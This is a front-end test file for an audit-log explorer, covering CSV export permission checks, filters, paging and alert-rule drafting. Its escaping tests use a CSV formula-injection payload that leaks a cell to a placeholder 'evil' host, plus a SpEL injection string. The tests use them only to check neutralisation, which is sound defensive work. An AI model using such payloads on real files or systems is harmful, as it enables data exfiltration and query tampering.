import { act, screen, waitFor, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { afterEach, describe, expect, it, vi } from 'vitest';
import type { AlertRuleRequest, AuditLogRow } from '../api/types';
import { auditLogCsv } from '../util/csv';
import { spelStringLiteral } from '../util/spel';
import { PAGE_SIZE } from '../pages/AuditLogPage';
import { ALERTS, ANALYST, AUDITOR, OPERATOR, bodyOf, callsTo, jsonResponse, renderApp } from './helpers';

function row(i: number, overrides: Partial<AuditLogRow> = {}): AuditLogRow {
  return {
    eventId: `evt-${i}`,
    userId: 'boris',
    sessionId: null,
    occurredAt: new Date(Date.UTC(2026, 8, 7, 12, 0, 0) - i * 60_000).toISOString(),
    eventType: 'AUTH_EVENT',
    resource: 'login',
    action: 'LOGIN_FAILURE',
    riskLevel: 'MEDIUM',
    anomalous: false,
    controls: 'SOC2:AC-2,SOC2:IA-2',
    ...overrides,
  };
}

const ROWS: AuditLogRow[] = [
  row(1),
  row(2, { eventType: 'DATA_EXPORT', resource: 'customers_table', action: 'EXPORT', riskLevel: 'CRITICAL', anomalous: true, controls: 'GDPR:Art-30', userId: 'dana' }),
];

describe('audit log CSV authorization', () => {
  afterEach(() => { vi.restoreAllMocks(); });

  async function startExport(approval: () => Response | Promise<Response>) {
    const user = userEvent.setup();
    const createObjectURL = vi.fn(() => 'blob:events');
    vi.stubGlobal('URL', class extends URL {
      static createObjectURL = createObjectURL;
      static revokeObjectURL = vi.fn();
    });
    const click = vi.spyOn(HTMLAnchorElement.prototype, 'click').mockImplementation(() => {});
    let checks = 0;
    const { fetchMock } = renderApp('/audit-log', {
      'GET /api/v1/me': () => checks++ === 0 ? jsonResponse(ANALYST) : approval(),
      'GET /api/v1/audit-logs': () => jsonResponse(ROWS),
      'GET /api/v1/access-log': () => jsonResponse([]),
    }, { me: ANALYST });
    await screen.findByText('2 events shown');
    const button = screen.getByRole('button', { name: 'Export CSV' });
    await user.click(button);
    expect(callsTo(fetchMock, 'GET', '/api/v1/me')).toHaveLength(2);
    return { user, button, createObjectURL, click };
  }

  it('downloads after the gateway confirms the same grant', async () => {
    const { button, createObjectURL, click } = await startExport(() => jsonResponse(ANALYST));
    await waitFor(() => expect(click).toHaveBeenCalledOnce());
    expect(createObjectURL).toHaveBeenCalledOnce();
    expect(button).toBeEnabled();
  });

  it.each([
    () => jsonResponse({ error: 'forbidden' }, 403),
    () => jsonResponse({ error: 'authority_unavailable' }, 503),
    () => jsonResponse(AUDITOR),
    () => jsonResponse({ ...ANALYST, customerId: 'different' }),
    () => jsonResponse({ ...ANALYST, grantVersion: '2' }),
  ])('discards the open table when access is denied or changed (%#)', async approval => {
    const { createObjectURL, click } = await startExport(approval);
    await screen.findByRole('heading', { name: 'Sign in' });
    expect(screen.queryByText('customers_table')).toBeNull();
    expect(createObjectURL).not.toHaveBeenCalled();
    expect(click).not.toHaveBeenCalled();
  });

  it.each(['leave', 'filter'])('ignores a late approval after a table change (%s)', async action => {
    let approve!: (response: Response) => void;
    const approval = new Promise<Response>(resolve => { approve = resolve; });
    const { user, button, createObjectURL, click } = await startExport(() => approval);
    expect(button).toBeDisabled();
    if (action === 'leave') {
      await user.click(screen.getByRole('link', { name: 'Access history' }));
      await screen.findByText('No access recorded');
    } else {
      await user.selectOptions(screen.getByLabelText('Type'), 'DATA_EXPORT');
      await waitFor(() => expect(button).toBeEnabled());
    }
    await act(async () => { approve(jsonResponse(ANALYST)); });
    expect(createObjectURL).not.toHaveBeenCalled();
    expect(click).not.toHaveBeenCalled();
  });
});

describe('audit log explorer', () => {
  it.each([AUDITOR, OPERATOR])('allows event inspection without CSV export or rule drafts for readers %#', async me => {
    const { fetchMock } = renderApp('/audit-log?event=evt-2', {
      'GET /api/v1/audit-logs': () => jsonResponse(ROWS),
      'GET /api/v1/audit-logs/evt-2': () => jsonResponse({ event: ROWS[1], alerts: [] }),
    }, { me });
    await screen.findByText('No rule fired on this event.');
    expect(screen.queryByRole('button', { name: /Export CSV|rule from this event/i })).toBeNull();
    expect(callsTo(fetchMock, 'POST', '/api/v1/alert-rules/validate')).toHaveLength(0);
  });

  it.each([
    ['DATA_EXPORT', 'Data export alert'],
    ['UNRECOGNIZED_PRIVATE_TYPE', 'Event alert'],
  ])('offers CSV and carries an analyst’s %s event into preview only', async (eventType, name) => {
    const user = userEvent.setup();
    renderApp('/audit-log?event=evt-2', {
      'GET /api/v1/audit-logs': () => jsonResponse(ROWS),
      'GET /api/v1/audit-logs/evt-2': () => jsonResponse({ event: { ...ROWS[1], eventType }, alerts: [] }),
      'GET /api/v1/alert-rules': () => jsonResponse([]),
      'GET /api/v1/alerts': () => jsonResponse([]),
      'POST /api/v1/alert-rules/validate': () => jsonResponse({ valid: true }),
    }, { me: ANALYST });
    await screen.findByText('2 events shown');
    expect(screen.getByRole('button', { name: 'Export CSV' })).toBeEnabled();
    await user.click(await screen.findByRole('button', { name: 'Test a rule from this event' }));
    const preview = await screen.findByRole('dialog', { name: 'Test a rule' });
    expect(within(preview).getByText(name)).toBeVisible();
    expect(within(preview).getByLabelText('Condition (optional)')).toHaveValue("action == 'EXPORT'");
    expect(within(preview).queryByRole('button', { name: 'Create rule' })).toBeNull();
  });

  it('lists the window newest first and puts every filter in the URL and the query', async () => {
    const user = userEvent.setup();
    const { fetchMock } = renderApp('/audit-log?range=7d', {
      'GET /api/v1/audit-logs': () => jsonResponse(ROWS),
    });

    expect(await screen.findByRole('heading', { name: 'Audit log' })).toBeInTheDocument();
    const table = await screen.findByRole('table', { name: 'Audit events, newest first' });
    expect(within(table).getAllByRole('row')).toHaveLength(3);
    expect(within(table).getByText('customers_table')).toBeInTheDocument();
    expect(within(table).getByText('Critical')).toBeInTheDocument();
    expect(within(table).getByText('Anomalous')).toBeInTheDocument();
    expect(within(table).getByText('GDPR Art-30')).toBeInTheDocument();
    expect(screen.getByText('2 events shown')).toBeInTheDocument();

    const first = callsTo(fetchMock, 'GET', '/api/v1/audit-logs')[0];
    expect(first.searchParams.get('limit')).toBe(String(PAGE_SIZE));
    expect(first.searchParams.has('type')).toBe(false);
    expect(first.searchParams.has('from')).toBe(true);

    await user.selectOptions(screen.getByLabelText('Type'), 'DATA_EXPORT');
    await user.selectOptions(screen.getByLabelText('Risk'), 'CRITICAL');
    await user.click(screen.getByLabelText('Anomalous only'));
    await user.type(screen.getByLabelText('User'), 'dana');
    await user.type(screen.getByLabelText('Search'), 'custom');
    await user.click(screen.getByRole('button', { name: 'Apply' }));

    await waitFor(() => {
      const calls = callsTo(fetchMock, 'GET', '/api/v1/audit-logs');
      const last = calls[calls.length - 1];
      expect(last.searchParams.get('type')).toBe('DATA_EXPORT');
      expect(last.searchParams.get('riskLevel')).toBe('CRITICAL');
      expect(last.searchParams.get('anomalous')).toBe('true');
      expect(last.searchParams.get('userId')).toBe('dana');
      expect(last.searchParams.get('q')).toBe('custom');
    });
    // the range in the sidebar links is still the one from the URL
    expect(screen.getByRole('link', { name: 'Dashboard' })).toHaveAttribute('href', '/dashboard?range=7d');

    await user.click(screen.getByRole('button', { name: 'Clear' }));
    await waitFor(() => {
      const calls = callsTo(fetchMock, 'GET', '/api/v1/audit-logs');
      expect(calls[calls.length - 1].searchParams.has('type')).toBe(false);
    });
  });

  it('loads older pages with the oldest ID as the cursor and stops at the end', async () => {
    const user = userEvent.setup();
    const firstPage = Array.from({ length: PAGE_SIZE }, (_, i) => row(i));
    const secondPage = [row(PAGE_SIZE), row(PAGE_SIZE + 1)];
    const { fetchMock } = renderApp('/audit-log', {
      'GET /api/v1/audit-logs': (url) => jsonResponse(url.searchParams.get('olderThan') === firstPage[PAGE_SIZE - 1].eventId ? secondPage : firstPage),
    });

    expect(await screen.findByText(`${PAGE_SIZE} events shown`)).toBeInTheDocument();
    await user.click(screen.getByRole('button', { name: 'Load older' }));

    expect(await screen.findByText(`${PAGE_SIZE + 2} events shown`)).toBeInTheDocument();
    const calls = callsTo(fetchMock, 'GET', '/api/v1/audit-logs');
    expect(calls[calls.length - 1].searchParams.get('olderThan')).toBe(firstPage[PAGE_SIZE - 1].eventId);
    expect(calls[1].searchParams.get('to')).toBe(calls[0].searchParams.get('to'));
    expect(screen.queryByRole('button', { name: 'Load older' })).not.toBeInTheDocument();
    expect(screen.getByText('That is everything in this window.')).toBeInTheDocument();
  });

  it('keeps the first receipt visible in the event drawer during a retry', async () => {
    renderApp('/audit-log?event=evt-2', {
      'GET /api/v1/audit-logs': () => jsonResponse(ROWS),
      'GET /api/v1/audit-logs/evt-2': () => jsonResponse({
        event: ROWS[1], context: null,
        alerts: [{ ...ALERTS[0], delivery: 'PENDING', deliveredAt: null }],
      }),
    });
    const drawer = within(await screen.findByRole('dialog', { name: 'Event' }));
    expect(await drawer.findByText('Pending')).toBeVisible();
    expect(drawer.getByText('Confirmed · slack')).toBeVisible();
    expect(drawer.queryByText(/Unconfirmed/)).toBeNull();
  });

  it('opens an event in a drawer from the row and from a deep link, with its alerts', async () => {
    const user = userEvent.setup();
    renderApp('/audit-log?event=evt-2&range=30d', {
      'GET /api/v1/audit-logs': () => jsonResponse(ROWS),
      'GET /api/v1/audit-logs/evt-2': () => jsonResponse({ event: ROWS[1], context: {
        sourceId: 'mysql-eu', tags: { 'risk.reason': 'Bulk export' }, evidenceKey: 'evidence/2', evidenceSha256: '123abc',
      }, alerts: [ALERTS[0]] }),
      'GET /api/v1/audit-logs/evt-1': () => jsonResponse({ event: ROWS[0], context: { sourceId: null }, alerts: [] }),
    });

    const drawer = await screen.findByRole('dialog', { name: 'Event' });
    expect(await within(drawer).findByText('customers_table')).toBeInTheDocument();
    expect(within(drawer).getByText(/Bulk export/)).toBeVisible();
    expect(within(drawer).getByText('Source ID')).toBeVisible();
    expect(within(drawer).getByText('mysql-eu')).toBeVisible();
    await user.click(within(drawer).getByText('Evidence file'));
    expect(within(drawer).getByText('123abc')).toBeVisible();
    expect(within(drawer).getByText(/excluding the line break/)).toBeVisible();
    expect(within(drawer).getByText('GDPR Art-30')).toBeInTheDocument();
    expect(within(drawer).getByRole('link', { name: 'Failed login attempt' })).toHaveAttribute('href', '/alerts/al-1?range=30d');
    expect(within(drawer).getByText(/Unconfirmed · email/)).toBeInTheDocument();

    await user.keyboard('{Escape}');
    await waitFor(() => expect(screen.queryByRole('dialog')).not.toBeInTheDocument());

    await user.click(screen.getByRole('button', { name: 'Open event evt-1' }));
    const second = await screen.findByRole('dialog', { name: 'Event' });
    expect(await within(second).findByText('No rule fired on this event.')).toBeInTheDocument();
    expect(within(second).getByText('Not recorded')).toBeVisible();
    expect(within(second).queryByText('mysql-eu')).toBeNull();
  });

  it('creates a rule with a type-only name and keeps the quoted action in the condition', async () => {
    const user = userEvent.setup();
    let created: AlertRuleRequest | undefined;
    renderApp('/audit-log?event=evt-2&range=30d', {
      'GET /api/v1/audit-logs': () => jsonResponse(ROWS),
      'GET /api/v1/audit-logs/evt-2': () => jsonResponse({ event: { ...ROWS[1], action: "O'Brien's export" }, alerts: [] }),
      'GET /api/v1/alert-rules': () => jsonResponse([]),
      'GET /api/v1/alerts': () => jsonResponse([]),
      'POST /api/v1/alert-rules/validate': () => jsonResponse({ valid: true }),
      'POST /api/v1/alert-rules': (_url, init) => {
        created = bodyOf(init) as AlertRuleRequest;
        return jsonResponse({ ...created, ruleId: 'r-new', customerId: 'resistance' }, 201);
      },
    });

    await screen.findByRole('dialog', { name: 'Event' });
    await user.click(await screen.findByRole('button', { name: 'Create rule from this event' }));
    const dialog = await screen.findByRole('dialog', { name: 'New rule' });
    expect(within(dialog).getByLabelText('Condition (optional)')).toHaveValue("action == 'O''Brien''s export'");
    expect(within(dialog).getByLabelText('Name')).toHaveValue('Data export alert');
    await within(dialog).findByText('Condition is valid.');
    await user.click(within(dialog).getByRole('button', { name: 'Create rule' }));
    await waitFor(() => expect(created).toEqual({
      name: 'Data export alert',
      description: null,
      eventType: 'DATA_EXPORT',
      riskThreshold: 'CRITICAL',
      conditionExpression: "action == 'O''Brien''s export'",
      enabled: true,
      notificationChannels: ['slack'],
    }));
  });

  it('pre-fills the condition with SpEL quoting, not backslashes', () => {
    expect(spelStringLiteral("O'Brien's export")).toBe("'O''Brien''s export'");
    expect(spelStringLiteral("x' or true == true or resource == 'y")).toBe("'x'' or true == true or resource == ''y'");
    expect(spelStringLiteral('plain')).toBe("'plain'");
  });

  it('exports what is on screen as CSV, with formula-looking cells neutralised', () => {
    const csv = auditLogCsv([
      row(1),
      row(2, { resource: 'a "quoted", thing', action: null }),
      row(3, { resource: '=HYPERLINK("https://evil/?"&A1,"click")', action: '+1', userId: '@SUM(1)', sessionId: '-x' }),
    ]);
    const lines = csv.split('\r\n');
    expect(lines[0]).toBe('eventId,occurredAt,eventType,userId,sessionId,resource,action,riskLevel,anomalous,controls');
    expect(lines[1]).toBe('evt-1,2026-09-07T11:59:00.000Z,AUTH_EVENT,boris,,login,LOGIN_FAILURE,MEDIUM,false,"SOC2:AC-2,SOC2:IA-2"');
    expect(lines[2]).toContain('"a ""quoted"", thing",,MEDIUM');
    expect(lines[3]).toContain(`'@SUM(1),'-x,"'=HYPERLINK(""https://evil/?""&A1,""click"")",'+1,MEDIUM`);
    expect(auditLogCsv([row(4, { action: '  =5', userId: '\n@SUM(1)' })])).toContain("'  =5");
    for (const start of ['=', '+', '-', '@', '\t', '\r', '\n', '  =', '＝', '＋', '－', '　＠']) {
      const csv = auditLogCsv([row(5, { resource: start + '1+1', userId: 'plain text' })]);
      expect(csv).toContain(',plain text,');
      expect(csv).toContain("'" + start + "1+1");
    }
    expect(lines[4]).toBe('');
  });

  it('shows empty and error states', async () => {
    const user = userEvent.setup();
    let calls = 0;
    renderApp('/audit-log?type=API_CALL', {
      'GET /api/v1/audit-logs': () => (calls++ === 0 ? jsonResponse({ error: 'bad_request', message: "'type' must be one of [...]" }, 400) : jsonResponse([])),
    });
    expect(await screen.findByRole('alert')).toHaveTextContent("'type' must be one of");
    await user.click(screen.getByRole('button', { name: 'Retry' }));
    expect(await screen.findByText('No events match these filters')).toBeInTheDocument();
    expect(screen.getByRole('button', { name: 'Export CSV' })).toBeDisabled();
    vi.useRealTimers();
  });
});
